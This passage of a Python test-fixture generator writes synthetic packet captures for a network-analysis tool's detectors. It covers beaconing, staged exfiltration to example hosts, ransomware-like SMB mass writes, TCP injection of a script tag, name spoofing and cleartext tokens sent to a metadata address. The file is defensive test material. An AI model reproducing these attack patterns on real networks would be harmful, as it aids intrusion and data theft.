    lambda u: b'\0' * 20 + L2(len(u)) + L2(len(u)) + L4(0x20000) + L4(len(n)) + L4(0) + L4(len(n)) + u + b'\0' * 8
)(n.encode('utf-16le'))
dcom(1, 'samr', [64, 5, (50, acc('support2')), 58])
case('acct-new')
dcom(1, 'samr', [64, 5, 31])
case('acct-new--group')
dcom(1, 'samr', [64, 5, (50, acc('PC-0042$')), 58])
near('acct-new--computer-joins')
dcom(1, 'samr', [64, 5, 17, 34, 36])
near('acct-new--only-reads')
SRV = '_ldap._tcp.dc._msdcs.corp.example.local'
srvr = DNSRRSRV(rrname=SRV, type='SRV', ttl=600, priority=0, weight=100, port=389, target='dc1.corp.example.local')
[q(1 + k * 2, SRV, 'SRV', rcode=3) for k in range(3)]
case('dc-none')
q(1, SRV, 'SRV', an=srvr)
q(1.1, 'dc1.corp.example.local', an=rec('dc1.corp.example.local', DC2))
[lost(2 + k * 10, C, DC2, 389) for k in range(2)]
case('dc-none--silent', fin=60)
q(1, SRV.replace('_tcp.', '_tcp.Branch._sites.'), 'SRV', rcode=3)
q(1.1, SRV, 'SRV', an=srvr)
near('dc-none--site-without-a-controller')
hk = lambda ty, k: (lambda b: P4(len(b) + 10) + b'\x08\x1f' + b + b'\0' * 8)(
    (lambda x: P4(len(x)) + x)(P4(len(ty)) + ty + P4(32) + k) + P4(32) + b'\x33' * 32 + P4(83) + b'\x44' * 83
)
KX = (
    ['curve25519-sha256', 'ssh-ed25519']
    + ['aes256-gcm@openssh.com'] * 2
    + ['hmac-sha2-256'] * 2
    + ['none'] * 2
    + [''] * 2
)
shk = lambda t, k, ty=b'ssh-ed25519': conv(
    t,
    22,
    [
        (1, b'SSH-2.0-OpenSSH_9.6\r\n'),
        (0, b'SSH-2.0-OpenSSH_9.9\r\n'),
        (0, kex(KX)),
        (1, kex(KX)),
        (0, P4(44) + b'\6\x1e' + P4(32) + b'\x22' * 32 + b'\0' * 6),
        (1, hk(ty, bytes([k]) * 32)),
        (0, rnd(200)),
        (1, rnd(200)),
    ],
)
shk(1, 1)
shk(5, 1)
shk(9, 2)
case('ssh-hostkey')
[shk(1 + k * 3, 1 + k % 2) for k in range(6)]
case('ssh-hostkey--balancer')
shk(1, 1)
shk(5, 1)
shk(9, 2, b'ssh-dss-old')
near('ssh-hostkey--two-kinds-of-key')
RFB = b'RFB 003.008\n'
ini = b'\4\0\3\0' + b'\x20\x18\0\1\0\xff\0\xff\0\xff\x10\x08\0\0\0\0' + P4(4) + b'desk'
conv(1, 5900, [(1, RFB), (0, RFB), (1, b'\1\1'), (0, b'\1'), (1, b'\0\0\0\0'), (0, b'\1'), (1, ini)])
case('desk-open')
conv(
    1,
    5900,
    [
        (1, RFB),
        (0, RFB),
        (1, b'\1\2'),
        (0, b'\2'),
        (1, b'\x5c' * 16),
        (0, b'\x6a' * 16),
        (1, b'\0\0\0\0'),
        (0, b'\1'),
        (1, ini),
    ],
)
near('desk-open--vnc-with-password')
xs = lambda au: (
    b'l\0'
    + L2(11)
    + L2(0)
    + L2(18 if au else 0)
    + L2(16 if au else 0)
    + b'\0\0'
    + (b'MIT-MAGIC-COOKIE-1\0\0' + b'\5' * 16 if au else b'')
)
xr = b'\1\0' + L2(11) + L2(0) + L2(8) + b'\0' * 32
conv(1, 6000, [(0, xs(0)), (1, xr)])
case('desk-open--x11')
conv(1, 6000, [(0, xs(1)), (1, xr)])
near('desk-open--x11-with-cookie')
conv(1, 6000, [(0, xs(0)), (1, b'\0\x10' + L2(11) + L2(0) + L2(4) + b'No protocol spec')])
near('desk-open--x11-refused')
rs = lambda ans, s=S: conv(1, 873, [(1, b'@RSYNCD: 31.0\n'), (0, b'@RSYNCD: 31.0\n'), (0, b'backup\n'), (1, ans)], s=s)
rs(b'@RSYNCD: OK\n')
case('desk-open--rsync')
rs(b'@RSYNCD: AUTHREQD abcdefgh\n')
near('desk-open--rsync-with-password')
rs(b'@RSYNCD: OK\n', E1)
near('desk-open--public-mirror')
[q(1 + k * 3, UB, rcode=3) for k in range(4)]
case('upd-fail')
q(1, UB, an=rec(UB, E1))
[lost(2 + k * 8, C, E1, 80) for k in range(4)]
case('upd-fail--blocked', fin=60)
q(1, UB, an=rec(UB, E1))
[web(2 + k, '/ubuntu/dists/bionic/Release', 404, host=UB, s=E1) for k in range(4)]
case('upd-fail--old-version')
[web(2 + k * 2, '/ClientWebService/client.asmx', 503, me='POST', data=b'<a/>', port=8530) for k in range(4)]
case('upd-fail--wsus')
q(1, UB, an=rec(UB, E1))
[lost(2 + k * 4, C, E1, 80) for k in range(3)]
q(20, UB, an=rec(UB, E3))
web(21, '/ubuntu/dists/noble/InRelease', host=UB, s=E3)
near('upd-fail--another-mirror-worked', fin=60)
q(1, UB, an=rec(UB, E1))
web(2, '/ubuntu/a', 404, host=UB, s=E1)
web(3, '/ubuntu/b', host=UB, s=E1)
near('upd-fail--one-missing-file')
from scapy.all import ICMP


def ping(t, b, i, ans=0, a=C):
    put(t, ip(a, b) / ICMP(type=8, id=i, seq=1) / Raw(b'a' * 32))
    ans and put(t + 0.002, ip(b, a) / ICMP(type=0, id=i, seq=1) / Raw(b'a' * 32))


[ping(1 + k * 0.05, '10.20.3.%d' % (1 + k), k, k % 9 == 0) for k in range(60)]
case('scan-host--ping')
[ping(1 + k * 0.2 + r * 6, '10.20.3.%d' % (1 + k), k + r * 50) for r in range(8) for k in range(20)]
near('scan-host--monitor-of-hosts-that-are-off')
conv(
    1,
    80,
    rr('/ads/client31.dll?GetSAd=1', body=b'<html><script src="/a.js"></script></html>', host='ads.example.com'),
    s=E1,
)
conv(2, 80, rr('/beacon.dll?c=2', body=b'GIF89a\1\0\1\0\0\0\0;', host='ads.example.com'), s=E1)
near('exe-http--page-made-by-a-dll')
conv(1, 80, rr('/x/up.dll', body=b'\x9a\x4f\1\x88' + pad(400), host='files.example.net'), s=E1)
case('exe-http--scrambled')

# the file itself: the time that goes back, the blocks of the pcapng, and the same bytes with two contents
T0 = 1797940800


def block(ty, b, e='<', tail=None):
    b += b'\0' * (-len(b) % 4)
    n = len(b) + 12
    return struct.pack(e + 'II', ty, n) + b + struct.pack(e + 'I', tail or n)


def section(e='<', ifs=1, snap=0):
    return block(0x0A0D0D0A, struct.pack(e + 'IHHq', 0x1A2B3C4D, 1, 0, -1), e) + b''.join(
        block(1, struct.pack(e + 'HHI', 1, 0, snap), e) for _ in range(ifs)
    )


def packet(t, b, i=0, e='<', cl=None, ol=None, **k):
    u = int((T0 + t) * 1e6)
    return block(
        6,
        struct.pack(e + 'IIIII', i, u >> 32, u & 0xFFFFFFFF, len(b) if cl is None else cl, len(b) if ol is None else ol)
        + b,
        e,
        **k,
    )


def day(n=12, t=1):  # a healthy half minute, as a list of (time, bytes)
    for k in range(n):
        f = Tcp(t + k * 2, C, S, 443, 0.004).open()
        f.req(pad(200), pad(300), 0.01)
        f.close()
    o = sorted(gen.OUT, key=lambda x: x[0])
    gen.OUT.clear()
    return [(t, b) for t, b, _ in o]


def write(path, *parts):
    open(path, 'wb').write(b''.join(parts))


def plain(path, l):
    write(
        path,
        struct.pack('<IHHiIII', 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1),
        *[struct.pack('<IIII', T0 + int(t), int(round(t % 1 * 1e6)) % 1000000, len(b), len(b)) + b for t, b in l],
    )


l = day()
m = len(l) // 2 + 3
plain(D + 'cap-time-back.pcap', [(t - (5 if i >= m else 0), b) for i, (t, b) in enumerate(l)])
write(
    D + 'cap-time-back--many-queues.pcapng',
    section(),
    *[packet(t - (0.004 if i % 9 == 5 else 0), b) for i, (t, b) in enumerate(l)],
)
plain(NEAR + 'cap-time-back--one-small-step.pcap', [(t - (0.02 if i >= m else 0), b) for i, (t, b) in enumerate(l)])
write(
    NEAR + 'cap-time-back+cap-ng-meta--two-interfaces-one-clock-behind.pcapng',
    section(ifs=2),
    *[packet(t - (3 if i % 2 else 0), b, i % 2) for i, (t, b) in enumerate(l)],
)
write(
    D + 'cap-ng-meta.pcapng',
    section(),
    *[
        packet(t, b, **({m: dict(i=4), m + 5: dict(ol=len(b) - 9), m + 9: dict(tail=8)}.get(i, {})))
        for i, (t, b) in enumerate(l)
    ],
)
write(
    NEAR + 'cap-ng-meta--two-sections-and-a-new-block.pcapng',
    section(),
    *[packet(t, b) for t, b in l[:m]],
    block(0x0BAD, b'a block that nobody knows'),
    section('>', snap=96),
    *[packet(t, b[:96], e='>', ol=len(b)) for t, b in l[m:]],
)
OKP = b'HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 41\r\n\r\n'
GOOD, EVIL = OKP + b'<p>The page that the server has made.</p>', OKP + b'<script src="//cdn.example.net/x.js">    '


def twice(
    first, second, ttl=None, at=None
):  # a server that answers, and the same stretch of data once more, before the client confirms it
    f = Tcp(1, C, E1, 80, 0.02)
    f.q[1] = f.q[1] if at is None else at - 1
    f.open()
    f.send(0, b'GET / HTTP/1.1\r\nHost: www.example.com\r\n\r\n')
    f.t += 0.004
    s = f.q[1]
    f.raw(1, 'PA', first, ttl=ttl)
    f.q[1] = (s + len(first)) % 2**32
    for o, b in second:
        f.raw(1, 'PA', b, seq=(s + o) % 2**32, t=f.t + 0.003 + o * 1e-6)
    f.t += 0.01
    f.ackit(0)
    [f.req(pad(200), 20000) for _ in range(6)]
    f.close()  # and the rest of the visit


twice(EVIL, [(0, GOOD)], ttl=61)
case('tcp-conflict')
twice(GOOD, [(0, GOOD[:70]), (70, GOOD[70:100] + b'?' + GOOD[101:])], at=2**32 - 60)
case('tcp-conflict--across-the-zero')
twice(GOOD, [(0, GOOD[:33]), (33, GOOD[33:80]), (80, GOOD[80:])])
near('tcp-conflict--sent-again-in-pieces')
f = Tcp(1, C, S, 9100, 0.004).open()
f.req(pad(200), pad(300))
[
    (f.raw(0, 'A', b'\0' if k % 2 else b'x', seq=f.q[0] - 1, t=f.t + 5 * k), f.raw(1, 'A', t=f.t + 5 * k + 0.01))
    for k in range(1, 5)
]
near('tcp-conflict--keepalive-with-any-byte')
twice(GOOD, [])
a = [(t, b) for t, b, _ in gen.OUT]
gen.OUT.clear()
write(
    NEAR + 'tcp-conflict--two-sides-of-a-device-that-rewrites.pcapng',
    section(ifs=2),
    *[
        packet(t + g, b.replace(b'server has', b'proxy  has') if i else b, i)
        for t, b in a
        for i, g in ((0, 0), (1, 0.0002))
    ],
)


# a token that anyone on the way can use again
def ask(
    hd='', url='/v1/orders', s=S, host='api.example.local'
):  # three requests of one client, with a header of the request
    f = Tcp(1, C, s, 80, 0.004).open()
    for _ in range(3):
        f.send(0, ('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: sync/2.1\r\n%s\r\n' % (url, host, hd)).encode())
        f.t += 0.01
        f.send(1, b'HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 11\r\n\r\n{"ok":true}')
        f.t += 0.001
        f.ackit(0)
        f.t += 0.3
    f.close()


SEEN = 'Canary7Kq2vXw9TzR4'  # tests/intel.js looks for this value in everything that the analysis returns
ask('Authorization: Bearer %s\r\n' % SEEN)
case('clear-token')
ask('X-Api-Key: %s\r\n' % SEEN)
case('clear-token--api-key')
ask(url='/v1/orders?page=2&access_token=' + SEEN)
case('clear-token--in-the-address')
ask('Authorization: Bearer ${TOKEN_OF_THE_API}\r\n')
near('clear-token--never-filled-in')
ask('X-Api-Key: \r\n')
near('clear-token--empty')
ask('X-Auth-Token: %s\r\n' % SEEN, '/latest/meta-data/', s='169.254.169.254', host='169.254.169.254')
near('clear-token--metadata-of-the-cloud')
ask(url='/list?page_token=' + SEEN)
near('clear-token--next-page')


# a server of the Internet that signs its own certificate, and a client that goes on or stops there
def own(cn):  # TLS record with a certificate whose owner is its issuer
    der = lambda t, b: bytes([t]) + (bytes([len(b)]) if len(b) < 128 else b'\x82' + P2(len(b))) + b
    alg = der(0x30, b'\6\x09\x2a\x86\x48\x86\xf7\x0d\1\1\x0b\5\0')
    who = der(0x30, der(0x31, der(0x30, b'\6\3\x55\4\3' + der(0x0C, cn))))
    c = der(
        0x30,
        der(
            0x30,
            b'\xa0\3\2\1\2\2\1\7'
            + alg
            + who
            + b'\x30\x1e\x17\x0d250101000000Z\x17\x0d350101000000Z'
            + who
            + der(0x30, alg + der(3, b'\0' * 140)),
        )
        + alg
        + der(3, b'\0' * 140),
    )
    b = P4(len(c) + 3)[1:] + P4(len(c))[1:] + c
    h = b'\x0b' + P4(len(b))[1:] + b
    return b'\x16\3\3' + P2(len(h)) + h


def hel0():
    b = b'\x03\x03' + random.randbytes(32) + b'\0\0\4\xc0\x2f\0\x35\1\0'
    h = b'\1' + P4(len(b))[1:] + b
    return b'\x16\3\1' + P2(len(h)) + h  # no name asked for


def calls(n, cn, port=443, sni='', s=E1, c=C, gap=40, stop=0, t=1):
    for k in range(n):
        conv(
            t + k * gap,
            port,
            [(0, hel0() if not sni else hel(sni)), (1, shello() + own(cn))]
            + (
                [(0, b'\x15\3\3\0\2\2\x30')]
                if stop == 1
                else [(0, b'\x16\3\3\0\x46' + pad(70)), (1, b'\x14\3\3\0\1\1\x16\3\3\0\x28' + pad(40))]
                + (
                    [(0, b'\x15\3\3\0\x1a' + pad(26))]
                    if stop
                    else [(0, b'\x17\3\3\0\xc8' + pad(200)), (1, b'\x17\3\3\1\x2c' + pad(300))]
                )
            ),
            c=c,
            s=s,
        )


calls(4, b'localhost')
case('cert-out')
calls(1, b'example.org', 4433, 'cdn.example.net')
case('cert-out--name-that-is-not-there')
calls(4, b' ')
case('cert-out--with-an-empty-name')
calls(4, b'localhost', stop=1)
near('cert-out--refused')
calls(4, b'localhost', stop=2)
near('cert-out--goodbye-after-the-handshake')
calls(4, b'nas.example.net', sni='nas.example.net')
near('cert-out--known-by-its-name')
calls(4, b'localhost', s=S)
near('cert-out--inside')

# names of the local network
from scapy.all import DNS, DNSQR, DNSRR


def said(t, who, name, a, x, sport=50100, c=C):
    put(
        t,
        ip(who, c)
        / UDP(sport=5355, dport=sport)
        / DNS(id=x, qr=1, rd=0, ra=0, qd=DNSQR(qname=name), an=DNSRR(rrname=name, rdata=a, ttl=30)),
    )


def asks(t, name, x, sport=50100, c=C):
    put(
        t,
        Ether(src=mac(c), dst='01:00:5e:00:00:fc')
        / IP(src=c, dst='224.0.0.252', ttl=1, id=x & 0xFFFF)
        / UDP(sport=sport, dport=5355)
        / DNS(id=x, rd=0, qd=DNSQR(qname=name)),
    )


def nbn(t, who, name, a, x, ty=0x20, grp=0, c=C):
    n = b''.join(bytes([65 + (b >> 4), 65 + (b & 15)]) for b in name.upper().ljust(15).encode() + bytes([ty]))
    put(
        t,
        ip(who, c)
        / UDP(sport=137, dport=137)
        / Raw(
            P2(x)
            + b'\x85\0\0\0\0\1\0\0\0\0'
            + b' '
            + n
            + b'\0'
            + P2(32)
            + P2(1)
            + P4(300)
            + P2(6)
            + P2(0x8000 if grp else 0)
            + bytes(map(int, a.split('.')))
        ),
    )


W1, W2 = '192.168.10.40', '192.168.10.66'
asks(1, 'files01', 71)
said(1.002, W2, 'files01', W2, 71)
said(1.006, W1, 'files01', W1, 71)
case('name-conflict-local')
for k, n in enumerate(['files01', 'printsrv', 'wpad', 'intranett', 'sharepiont', 'bkp-old']):
    asks(1 + k * 4, n, 80 + k, 50200 + k)
    said(1.002 + k * 4, W2, n, W2, 80 + k, 50200 + k)
case('name-conflict-local--answers-for-all')
nbn(1, W2, 'FILES01', W2, 90)
nbn(1.004, W1, 'FILES01', W1, 90)
case('name-conflict-local--netbios')
nbn(1, W2, 'CORP', W2, 91, 0x1C, 1)
nbn(1.004, W1, 'CORP', W1, 91, 0x1C, 1)
near('name-conflict-local--name-of-a-group')
asks(1, 'files01', 71)
said(1.002, W1, 'files01', W1, 71)
said(1.1, W1, 'files01', W1, 71)
asks(9, 'files01.corp', 72)
said(9.002, W1, 'files01.corp', W1, 72)
near('name-conflict-local--same-answer-again')


# many files of a server changed one after the other. act: 1 the file was there, 2 it is new, 3 it was there and is overwritten
def smbc(cmd, rsp, body, mid, st=0, nx=0):
    return (
        b'\xfeSMB@\0\0\0'
        + L4(st)
        + L2(cmd)
        + b'\1\0'
        + L4(1 if rsp else 0)
        + L4(nx)
        + struct.pack('<Q', mid)
        + L4(0)
        + L4(1)
        + struct.pack('<Q', 9)
        + b'\0' * 16
        + body
    )


def edits(n, dirs=6, act=1, how='w', read=0, st=0, name='docs\\team%02d\\report%04d.docx', mids=None):
    out = []
    m = mids or 10
    for k in range(n):
        u = (name % (k % dirs, k)).encode('utf-16le')
        f = struct.pack('<QQ', 7000 + k, 99)
        io = lambda a: L2(49) + L2(112) + L4(900) + b'\0' * 8 + f + b'\0' * 16
        q = lambda c, r, b, **o: (r, (lambda x: b'\0' + P4(len(x))[1:] + x)(smbc(c, r, b, m, **o)))
        out += [
            q(
                5,
                0,
                L2(57)
                + b'\0\0'
                + L4(2)
                + b'\0' * 16
                + L4(0x12019F)
                + L4(128)
                + L4(7)
                + L4(1 if act == 1 else 5)
                + L4(0x40)
                + L2(120)
                + L2(len(u))
                + b'\0' * 8
                + u,
            ),
            q(5, 1, L2(89) + b'\0\0' + L4(act) + b'\0' * 32 + b'\0' * 16 + L4(0x20) + L4(0) + f + b'\0' * 8, st=0),
        ]
        m += 1
        if read:
            out += [
                q(8, 0, L2(49) + b'\0\0' + L4(900) + b'\0' * 8 + f + b'\0' * 17),
                q(8, 1, L2(17) + b'\x50\0' + L4(900) + b'\0' * 8 + pad(900)),
            ]
            m += 1
        if how == 'w':
            out += [q(9, 0, io(0) + rnd(900)), q(9, 1, L2(17) + b'\0\0' + L4(900) + b'\0' * 8, st=st)]
        elif how == 'd':
            out += [q(17, 0, L2(33) + b'\1\x0d' + L4(1) + L2(96) + b'\0\0' + L4(0) + f + b'\1'), q(17, 1, L2(2), st=st)]
        elif how == 'r':
            out += [
                q(8, 0, L2(49) + b'\0\0' + L4(900) + b'\0' * 8 + f + b'\0' * 17),
                q(8, 1, L2(17) + b'\x50\0' + L4(900) + b'\0' * 8 + pad(900)),
            ]
        m += 1
        out += [q(6, 0, L2(24) + b'\0' * 6 + f), q(6, 1, L2(60) + b'\0' * 58)]
        m += 1
    return out


chg = lambda *a, **k: conv(1, 445, nego(3) + edits(*a, **k))
chg(130, read=1)
case('smb-mass-write')
chg(120, how='d')
case('smb-mass-write--deleted')
chg(130, act=2)
near('smb-mass-write--copy-of-new-files')
chg(130, how='r')
near('smb-mass-write--only-reads')
chg(130, st=0xC0000022)
near('smb-mass-write--refused-by-the-server')
chg(130, dirs=1)
near('smb-mass-write--one-folder')
chg(60)
near('smb-mass-write--sixty-files')
conv(1, 445, nego(3) + [(0, b'\0' + P4(len(x) + 52)[1:] + b'\xfdSMB' + rnd(48) + x) for x in [rnd(300)] * 300])
near('smb-mass-write--encrypted')


# contact at a pace that varies, and uploads in small pieces or shared among services
def visits(ts, sni='sync.example.net', s=E1, up=120, down=90, c=C):
    for t in ts:
        f = Tcp(t, c, s, 443, 0.03).open()
        f.send(0, hello(sni))
        f.t += 0.03
        f.send(1, shello())
        f.t += 0.01
        [(f.send(0, b'\x17\3\3' + pad(1400)), f.ackit(1)) for _ in range(up // 1400)]
        f.req(pad(up % 1400 or 1), pad(down))
        f.close()


def pace(n, every, lo, hi):
    out = [1]
    for _ in range(n - 1):
        out.append(out[-1] + every * random.uniform(lo, hi))
    return out


visits(pace(30, 60, 0.6, 1))
case('beacon--varying-pace', fin=30)
visits(
    [1 + sum(random.expovariate(1 / 60) for _ in range(k)) for k in range(1)]
    + sorted(random.uniform(2, 1800) for _ in range(29))
)
near('beacon--visits-at-any-time')
visits(pace(15, 20, 0.6, 1) + [400 + t for t in pace(20, 90, 0.6, 1)])
near('beacon--pace-that-changes')
visits(pace(11, 150, 0.6, 1))
near('beacon--eleven-visits')
for k, t in enumerate(pace(30, 60, 0.6, 1)):
    visits([t], up=[120, 3000, 9000, 700, 20000][k % 5])
near('beacon--each-visit-is-different')
big = lambda f, n, w=0: [
    (f.send(w, b'\x17\3\3' + b'q' * 61000), setattr(f, 't', f.t + 0.02), f.ackit(1 - w)) for _ in range(n)
]


def sends(ts, n, back=0, sni='files.example.net', s=E1, c=C):
    for t in ts:
        f = Tcp(t, c, s, 443, 0.02).open()
        f.send(0, hello(sni))
        f.t += 0.02
        f.send(1, shello())
        f.t += 0.001
        f.ackit(0)
        big(f, n)
        big(f, back, 1)
        f.close()


every = sorted([1, 4600] + [random.uniform(2, 4500) for _ in range(14)])
sends(every, 16, 2)
case('exfil--little-by-little')
sends(every, 16, 6)
near('exfil--as-much-back')
sends(every[:11], 16, 2)
near('exfil--eleven-uploads')
sends([1 + (t - 1) * 0.4 for t in every], 16, 2)
near('exfil--half-an-hour')
PL = [
    'drive.example.net',
    'paste.example.org',
    'box.example.com',
    'share.sample.net',
    'up.sample.org',
    'cdn.sample.com',
]
[sends([1 + 200 * k], 80, 8, n, '203.0.113.%d' % (20 + k)) for k, n in enumerate(PL)]
case('exfil--shared-among-services')
[
    sends([1 + 200 * k], 80, 8, n, '203.0.113.%d' % (20 + k))
    for k, n in enumerate(
        ['a.example.net', 'b.example.net', 'c.example.net', 'd.example.net', 'up.sample.org', 'cdn.sample.com']
    )
]
near('exfil--six-names-of-three-services')
[sends([1 + 200 * k], 8 if k else 400, 24 if k == 0 else 1, n, '203.0.113.%d' % (20 + k)) for k, n in enumerate(PL)]
near('exfil--one-service-got-most')


# the clock of the capture against the clocks of the machines, which each segment carries (TCP timestamps)
class Tick(Tcp):
    hz = 1000
    skip = (0, 0)  # skip: (moment, seconds) in which the clock of the capture jumps

    def raw(s, w, fl, data=b'', seq=None, ack=None, win=None, t=None, ttl=None):
        t = s.t if t is None else t
        a, b, x, y = (s.c, s.d, s.cp, s.p) if w == 0 else (s.d, s.c, s.p, s.cp)
        own = [7000000, 91000000]
        o = (
            [('MSS', 1460), ('SAckOK', b''), ('Timestamp', (own[w] + int(t * s.hz), 0)), ('NOP', None), ('WScale', 7)]
            if 'S' in fl
            else [('NOP', None), ('NOP', None), ('Timestamp', (own[w] + int(t * s.hz), 0))]
        )
        p = ip(a, b, s.ct if w == 0 else s.st) / TCP(
            sport=x,
            dport=y,
            flags=fl,
            seq=s.q[w] if seq is None else seq,
            ack=(s.q[1 - w] if ack is None else ack) if 'A' in fl else 0,
            window=win if win is not None else 501,
            options=o,
        )
        put(t + (s.skip[1] if t >= s.skip[0] else 0), p / Raw(data) if data else p)


def talk(
    n, skip=(1e9, 0), stop=None, hz=1000, lost=0, every=1
):  # n seconds of three conversations that never rest. stop: (from, to) in which the machines are quiet, or in which the capture lost them
    for k, s in enumerate([S, S2, E1]):
        f = Tick(1 + k * 0.1, C, s, 8000 + k)
        f.hz = hz
        f.skip = skip
        f.open()
        while f.t < n:
            q = stop and stop[0] <= f.t < stop[1]
            if q and not lost:
                f.t = stop[1] + k * 0.01
                continue
            if q:
                f.q[0] = (f.q[0] + 80) % 2**32
                f.q[1] = (f.q[1] + 120) % 2**32
                f.t += every
                continue
            f.req(pad(80), pad(120), 0.01)
            f.t += every


talk(90, (40, 30))
case('cap-clock-jump', fin=121)
talk(90, (40, 30), hz=100)
case('cap-clock-jump--slower-clocks', fin=121)
talk(90, stop=(40, 70))
near('cap-clock-jump+cap-lost--everybody-was-quiet', fin=91)
talk(90, (40, 3))
near('cap-clock-jump--three-seconds', fin=94)
talk(90, stop=(40, 70), lost=1)
case('cap-lost--stretch-not-recorded', fin=91)


# the receive window, and packets larger than the ones of the cable
def offer(edges, ackup=0):  # the receiver confirms and offers room up to each of these places
    f = Tcp(1, C, S, 8088).open()
    a = 0
    for e in edges:
        f.send(1, pad(1448))
        a += 1448
        f.t += 0.01
        f.raw(0, 'A', win=max(1, (e - a) // 128))
        f.t += 0.05
    f.close()


offer([90000, 60000, 58000, 120000, 80000, 79000, 140000, 99000, 98000, 150000])
case('tcp-win-shrink')
offer([64000] * 20)
near('tcp-win-shrink--smaller-as-data-arrives')
offer([90000, 60000, 120000, 80000, 140000, 99000, 150000])
near('tcp-win-shrink--out-of-order')
offer([90000, 89500, 89000, 88500, 88000, 87500])
near('tcp-win-shrink--less-than-one-segment')


def large(n, size, mss=1460):
    f = Tcp(1, C, S, 8089, opt=[('MSS', mss), ('SAckOK', b''), ('NOP', None), ('WScale', 7)]).open()
    f.send(0, pad(300))
    f.t += 0.01
    for _ in range(n):
        f.send(1, pad(size))
        f.t += 0.002
        f.ackit(0)
    f.close()


large(12, 14480)
case('cap-tcp-offload')
large(12, 8948, 8960)
near('cap-tcp-offload--jumbo-frames')
large(2, 14480)
near('cap-tcp-offload--two-packets')
large(12, 1448)
near('cap-tcp-offload--size-of-the-cable')
# what is lost and only the timer of the sender notices
f = Tcp(1, C, S, 8090).open()
f.send(0, pad(200))
f.t += 0.02
for k in range(12):
    x = pad(700)
    q = f.q[1]
    f.send(1, x)
    if k in (4, 8):
        for w in (0.3, 0.6, 1.2):
            f.t += w
            f.raw(1, 'PA', x, seq=q)
    f.t += 0.01
    f.ackit(0)
    f.t += 0.03
f.close()
case('tcp-loss--waits-for-the-timer')
# another protocol on a port that firewalls let through
conv(
    1,
    443,
    [(1, b'SSH-2.0-OpenSSH_9.6\r\n'), (0, b'SSH-2.0-OpenSSH_9.6\r\n')] + [(k % 2, pad(300)) for k in range(6)],
    s=E1,
)
case('ssh-odd--on-the-port-of-https')

# ---- what was silent before: an empty reply, a reply that stops halfway and a server that takes long to greet ----
GET = b'GET /report.pdf HTTP/1.1\r\nHost: app.example.local\r\n\r\n'


def shut(f, w):
    f.raw(w, 'FA')
    f.q[w] += 1
    f.t += 0.001
    f.raw(1 - w, 'FA')
    f.q[1 - w] += 1
    f.t += 0.004
    f.raw(w, 'A')


def empty(w):
    for k in range(3):
        f = Tcp(1 + k, C, S, 8082).open()
        f.send(0, GET)
        f.t += 0.02
        f.raw(1, 'A')
        f.t += 0.01
        shut(f, w)


empty(1)
case('app-empty')
empty(0)
near('app-empty--the-client-leaves-first')


def part(got, wait, end, all_=200000, q=GET, go=1):  # got: bytes that arrive. end: who leaves
    f = Tcp(1, C, S, 8083).open()
    f.send(0, q)
    f.t += 0.02
    x = (
        b'HTTP/1.1 200 OK\r\nContent-Type: application/pdf\r\nContent-Length: %d\r\n\r\n' % all_
        + b'%PDF-1.7\n'
        + b'.' * max(0, got - 9) * go
    )
    for i in range(0, len(x), 1448):
        f.send(1, x[i : i + 1448])
        f.t += 0.0004
        f.ackit(0)
    f.t += wait
    if end == 'rst':
        f.raw(0, 'RA')
    else:
        shut(f, end)


part(60000, 0.01, 1)
case('http-cut')
part(60000, 20, 'rst')
case('http-cut--the-data-stops')
part(60000, 0.01, 'rst')
near('http-cut--the-person-cancels')
part(200000, 0.01, 1)
near('http-cut--all-of-it')
part(0, 0.01, 1, q=GET.replace(b'GET', b'HEAD'), go=0)
near('http-cut+app-empty--only-the-headers-were-asked')


def greet(wait, port=25, say=1):
    for k in range(2):
        f = Tcp(1 + k * 12, C, S, port).open()
        f.t += wait
        if say:
            f.send(1, b'220 mail.example.local ESMTP\r\n')
            f.t += 0.001
            f.ackit(0)
            for q, a in ((b'EHLO pc\r\n', b'250 mail.example.local\r\n'), (b'QUIT\r\n', b'221 Bye\r\n')):
                f.send(0, q)
                f.t += 0.01
                f.send(1, a)
                f.t += 0.001
                f.ackit(0)
        f.close()


greet(3)
case('greet-slow')
greet(8, 3306, 0)
case('greet-slow--it-never-comes')
greet(1)
near('greet-slow--within-a-second')
greet(0.01, 22, 0)
near('greet-slow--a-probe-that-only-opens')


# ---- inside other packets, and uploads that were not counted ----
def tun(f):
    x = Tcp(1, C, S, 81)
    x.raw(0, 'S')
    x.q[0] += 1
    x.t += 0.002
    x.raw(1, 'RA', seq=0)
    web(2, '/a', 500)
    gen.OUT[:] = [(t, bytes(y), len(y)) for t, y in ((t, f(Ether(b))) for t, b, _ in gen.OUT)]


T1, T2 = '172.16.0.1', '172.16.0.2'
tun(lambda p: ip(T1, T2) / GRE() / p[IP])
case('tcp-refused--inside-gre')
tun(lambda p: ip(T1, T2) / GRE(proto=0x6558, key_present=1, key=7) / p)
case('tcp-refused--inside-gre-with-a-key')
tun(
    lambda p: (
        ip(T1, T2) / GRE(proto=0x88BE, seqnum_present=1, seqence_number=1) / Raw(struct.pack('>HHI', 0x1001, 5, 0)) / p
    )
)
case('tcp-refused--inside-erspan')
tun(
    lambda p: (
        ip(T1, T2)
        / GRE(proto=0x22EB, seqnum_present=1, seqence_number=1)
        / Raw(struct.pack('>HHIHH', 0x2001, 5, 9, 0, 0))
        / p
    )
)
case('tcp-refused--inside-erspan-iii')
tun(lambda p: ip(T1, T2) / p[IP])
case('tcp-refused--ip-inside-ip')
for k in range(9000):
    udp(1 + k * 0.002, C, E2, 50443, 443, b'\x43' + b'q' * 1199)
for k in range(300):
    udp(1.01 + k * 0.06, E2, C, 443, 50443, b'\x43' + b'a' * 30)
case('exfil--over-quic', snap=120)


def far(a, ct, st, n=170, d='203.0.113.99'):
    f = Tcp(1, a, d, 443, 0.02, cttl=ct, sttl=st).open()
    f.send(0, hello('files.example.net'))
    f.t += 0.02
    f.send(1, shello())
    f.t += 0.001
    f.ackit(0)
    for _ in range(n):
        f.send(0, b'\x17\3\3' + b'q' * 61000)
        f.t += 0.02
        f.ackit(1)
    f.close()


far('198.51.100.40', 64, 52)
case('exfil--public-addresses-inside', snap=160)
far('198.51.100.40', 55, 52)
near('exfil--between-two-others', snap=160)
far('198.51.100.40', 64, 52, d='198.51.7.9')
near('exfil--between-two-of-the-house', snap=160)


# ---- what the mirror lost in a row, and what only arrived out of order ----
def flow(n, drop=(), swap=()):
    f = Tcp(1, C, S, 8084, 0.002).open()
    f.send(0, GET)
